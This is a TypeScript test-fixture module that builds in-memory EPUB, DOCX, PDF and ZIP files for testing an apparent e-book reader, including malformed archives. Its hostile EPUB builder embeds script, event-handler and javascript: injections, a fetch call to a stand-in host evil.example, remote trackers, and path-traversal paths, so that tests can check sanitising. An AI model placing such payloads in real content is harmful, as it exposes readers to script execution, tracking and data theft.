// Builders for small original test documents (EPUB, DOCX, PDF, hostile ZIPs). Used by unit/integration tests and
// the smoke run; no third-party books are involved. They create files in memory, so nothing binary is committed.
import { crc32, deflateRawSync } from 'node:zlib';

export interface ZipSpec {
  name: string;
  data: string | Buffer;
  /** Store without compression (EPUB `mimetype` must be stored). */
  store?: boolean;
  /** Lie in the central directory, for hostile-archive tests. */
  declare?: { uncompressedSize?: number; compressedSize?: number; crc32?: number; flags?: number };
}

/** Minimal ZIP writer: local headers, central directory, end record. Names are written as given (even unsafe ones). */
export function buildZip(entries: ZipSpec[]): Buffer {
  const parts: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const e of entries) {
    const raw = typeof e.data === 'string' ? Buffer.from(e.data, 'utf8') : e.data;
    const method = e.store || raw.length === 0 ? 0 : 8;
    const body = method === 0 ? raw : deflateRawSync(raw);
    const name = Buffer.from(e.name, 'utf8');
    const crc = e.declare?.crc32 ?? crc32(raw);
    const csize = e.declare?.compressedSize ?? body.length;
    const usize = e.declare?.uncompressedSize ?? raw.length;
    const flags = (e.declare?.flags ?? 0) | 0x800;
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(flags, 6); local.writeUInt16LE(method, 8);
    local.writeUInt32LE(crc, 14); local.writeUInt32LE(csize, 18); local.writeUInt32LE(usize, 22); local.writeUInt16LE(name.length, 26);
    const cen = Buffer.alloc(46);
    cen.writeUInt32LE(0x02014b50, 0); cen.writeUInt16LE(20, 4); cen.writeUInt16LE(20, 6); cen.writeUInt16LE(flags, 8); cen.writeUInt16LE(method, 10);
    cen.writeUInt32LE(crc, 16); cen.writeUInt32LE(csize, 20); cen.writeUInt32LE(usize, 24); cen.writeUInt16LE(name.length, 28);
    cen.writeUInt32LE(offset, 42);
    central.push(cen, name);
    parts.push(local, name, body);
    offset += 30 + name.length + body.length;
  }
  const dir = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(entries.length, 8); end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(dir.length, 12); end.writeUInt32LE(offset, 16);
  return Buffer.concat([...parts, dir, end]);
}

const esc = (s: string): string => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');

export interface EpubOptions {
  title?: string;
  author?: string;
  language?: string;
  chapters?: number;
  /** Adds META-INF/encryption.xml with a non-font algorithm, as DRM does. */
  drm?: boolean;
  /** Adds the font-obfuscation-only encryption.xml, which is not DRM. */
  fontObfuscation?: boolean;
  fixedLayout?: boolean;
  /** Leave out the spine (invalid EPUB). */
  noSpine?: boolean;
  /** Extra entries (for example hostile paths). */
  extra?: ZipSpec[];
}

export function buildEpub(o: EpubOptions = {}): Buffer {
  const n = o.chapters ?? 2;
  const items = Array.from({ length: n }, (_, i) => `<item id="c${i + 1}" href="chapter${i + 1}.xhtml" media-type="application/xhtml+xml"/>`).join('');
  const spine = o.noSpine ? '<spine/>' : `<spine>${Array.from({ length: n }, (_, i) => `<itemref idref="c${i + 1}"/>`).join('')}</spine>`;
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bid">
 <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:identifier id="bid">urn:uuid:11111111-2222-3333-4444-555555555555</dc:identifier>
  <dc:title>${esc(o.title ?? 'The Lantern Orchard')}</dc:title>
  ${o.author === '' ? '' : `<dc:creator>${esc(o.author ?? 'Mira Vale')}</dc:creator>`}
  <dc:language>${o.language ?? 'en'}</dc:language>
  <dc:publisher>Nocturne Test Press</dc:publisher>
  ${o.fixedLayout ? '<meta property="rendition:layout">pre-paginated</meta>' : ''}
 </metadata>
 <manifest>${items}</manifest>
 ${spine}
</package>`;
  const entries: ZipSpec[] = [
    { name: 'mimetype', data: 'application/epub+zip', store: true },
    { name: 'META-INF/container.xml', data: '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>' },
    { name: 'OEBPS/content.opf', data: opf },
    ...Array.from({ length: n }, (_, i): ZipSpec => ({
      name: `OEBPS/chapter${i + 1}.xhtml`,
      data: `<html xmlns="http://www.w3.org/1999/xhtml"><head><title>Chapter ${i + 1}</title></head><body><h1>Chapter ${i + 1}</h1><p>Lantern light on the orchard path.</p></body></html>`
    }))
  ];
  if (o.drm) entries.push({ name: 'META-INF/encryption.xml', data: '<encryption xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><EncryptedData xmlns="http://www.w3.org/2001/04/xmlenc#"><EncryptionMethod Algorithm="http://www.w3.org/2001/04/xmlenc#aes128-cbc"/></EncryptedData></encryption>' });
  if (o.fontObfuscation) entries.push({ name: 'META-INF/encryption.xml', data: '<encryption xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><EncryptedData xmlns="http://www.w3.org/2001/04/xmlenc#"><EncryptionMethod Algorithm="http://www.idpf.org/2008/embedding"/></EncryptedData></encryption>' });
  return buildZip([...entries, ...(o.extra ?? [])]);
}

const CONTAINER = '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>';
const xhtmlPage = (title: string, body: string, head = ''): string => `<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>${esc(title)}</title>${head}</head><body>${body}</body></html>`;
const opfFor = (title: string, manifest: string, spine: string): string => `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="b"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="b">urn:uuid:0000-hostile</dc:identifier><dc:title>${esc(title)}</dc:title><dc:creator>Test Author</dc:creator><dc:language>en</dc:language></metadata><manifest>${manifest}</manifest><spine>${spine}</spine></package>`;

/**
 * A book that tries everything: scripts, event handlers, frames, objects, forms, script URLs, remote images and
 * stylesheets, hostile CSS, an SVG with a script and a remote image, and image and link paths that climb out of the archive.
 * A reader that is safe shows the readable words ("Readable words survive") and nothing else.
 */
export function buildHostileEpub(): Buffer {
  const body = `<h1>Hostile chapter</h1>
<p onclick="window.top.__pwned = 'click'">Readable words survive.</p>
<script>window.top.__pwned = 'script'; fetch('https://evil.example/steal');</script>
<img src="https://evil.example/tracker.gif" alt="tracker" onerror="window.top.__pwned = 'onerror'">
<img src="../../../../secret.png" alt="traversal"><img src="..%2f..%2fsecret.png" alt="encoded traversal"><img src="inside.png" alt="inside picture">
<iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/o.swf"></object><embed src="https://evil.example/e.swf">
<form action="https://evil.example/post"><input name="q" value="x"><button>Send</button></form>
<a href="javascript:window.top.__pwned='link'">script link</a> <a href="https://example.org/page">web link</a> <a href="chapter2.xhtml#top">next chapter</a>
<svg xmlns="http://www.w3.org/2000/svg"><script>window.top.__pwned='svg'</script><image href="https://evil.example/svg.png"/></svg>
<p style="position:fixed; top:0; left:0; width:100%; height:100%; background:url(https://evil.example/bg.png); color:red; font-style: italic">Styled paragraph.</p>
<div style="behavior:url(x.htc)">Plain division.</div>`;
  const head = '<style>body { background: url(https://evil.example/body.png); } p { font-weight: bold; position: absolute; } @import url("https://evil.example/x.css");</style><link rel="stylesheet" href="https://evil.example/remote.css"/><link rel="stylesheet" href="../../../../etc/style.css"/>';
  return buildZip([
    { name: 'mimetype', data: 'application/epub+zip', store: true },
    { name: 'META-INF/container.xml', data: CONTAINER },
    { name: 'OEBPS/content.opf', data: opfFor('Hostile Test Book', '<item id="c1" href="chapter1.xhtml" media-type="application/xhtml+xml"/><item id="c2" href="chapter2.xhtml" media-type="application/xhtml+xml"/>', '<itemref idref="c1"/><itemref idref="c2"/>') },
    { name: 'OEBPS/chapter1.xhtml', data: xhtmlPage('Hostile chapter', body, head) },
    { name: 'OEBPS/chapter2.xhtml', data: xhtmlPage('Second chapter', '<h1 id="top">Second chapter</h1><p>Still readable.</p>') },
    { name: 'OEBPS/inside.png', data: Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64') }
  ]);
}

/** A book with a damaged reading order: a section missing from the manifest, one whose file is missing, one with an unsupported type. */
export function buildBrokenSpineEpub(): Buffer {
  return buildZip([
    { name: 'mimetype', data: 'application/epub+zip', store: true },
    { name: 'META-INF/container.xml', data: CONTAINER },
    {
      name: 'OEBPS/content.opf',
      data: opfFor('Broken Spine Book',
        '<item id="a" href="a.xhtml" media-type="application/xhtml+xml"/><item id="b" href="gone.xhtml" media-type="application/xhtml+xml"/><item id="d" href="d.xhtml" media-type="application/xhtml+xml"/>',
        '<itemref idref="a"/><itemref idref="ghost"/><itemref idref="b"/><itemref idref="d"/>')
    },
    { name: 'OEBPS/a.xhtml', data: xhtmlPage('First', '<h1>First section</h1><p>The first section is fine.</p>') },
    { name: 'OEBPS/d.xhtml', data: xhtmlPage('Last', '<h1>Last section</h1><p>The last section is fine too.</p>') }
  ]);
}

export interface DocxOptions { title?: string; author?: string; comments?: boolean; macro?: boolean; omitDocument?: boolean }

export function buildDocx(o: DocxOptions = {}): Buffer {
  const main = o.macro ? 'application/vnd.ms-word.document.macroEnabled.main+xml' : 'application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml';
  const entries: ZipSpec[] = [
    { name: '[Content_Types].xml', data: `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="${main}"/></Types>` },
    { name: '_rels/.rels', data: '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>' },
    { name: 'docProps/core.xml', data: `<?xml version="1.0"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>${esc(o.title ?? 'Notes from the Observatory')}</dc:title><dc:creator>${esc(o.author ?? 'Ines Marrow')}</dc:creator></cp:coreProperties>` }
  ];
  if (!o.omitDocument) entries.push({ name: 'word/document.xml', data: '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Starlight over the tower.</w:t></w:r></w:p></w:body></w:document>' });
  if (o.comments) entries.push({ name: 'word/comments.xml', data: '<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>' });
  return buildZip(entries);
}

export interface PdfOptions { title?: string; author?: string; pages?: number; encrypted?: boolean; truncated?: boolean }

/** A small, structurally valid PDF with a correct cross-reference table. */
export function buildPdf(o: PdfOptions = {}): Buffer {
  const pages = o.pages ?? 1;
  const objs: string[] = [];
  const pageIds = Array.from({ length: pages }, (_, i) => 4 + i);
  objs.push('<< /Type /Catalog /Pages 2 0 R >>');
  objs.push(`<< /Type /Pages /Kids [${pageIds.map((id) => `${id} 0 R`).join(' ')}] /Count ${pages} >>`);
  const info = `<< /Title (${(o.title ?? 'Orbit Almanac').replace(/[()\\]/g, '')}) /Author (${(o.author ?? 'Tomas Wren').replace(/[()\\]/g, '')}) >>`;
  objs.push(info);
  for (let i = 0; i < pages; i++) objs.push('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 200] >>');
  if (o.encrypted) objs.push('<< /Filter /Standard /V 2 /R 3 /O (xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx) /U (yyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy) /P -4 >>');
  let out = '%PDF-1.4\n';
  const offsets: number[] = [];
  objs.forEach((body, i) => {
    offsets.push(out.length);
    out += `${i + 1} 0 obj\n${body}\nendobj\n`;
  });
  const xref = out.length;
  out += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n${offsets.map((o2) => `${String(o2).padStart(10, '0')} 00000 n \n`).join('')}`;
  out += `trailer\n<< /Size ${objs.length + 1} /Root 1 0 R /Info 3 0 R${o.encrypted ? ` /Encrypt ${objs.length} 0 R` : ''} >>\nstartxref\n${xref}\n`;
  if (!o.truncated) out += '%%EOF\n';
  else out = out.slice(0, Math.floor(out.length * 0.5));
  return Buffer.from(out, 'latin1');
}
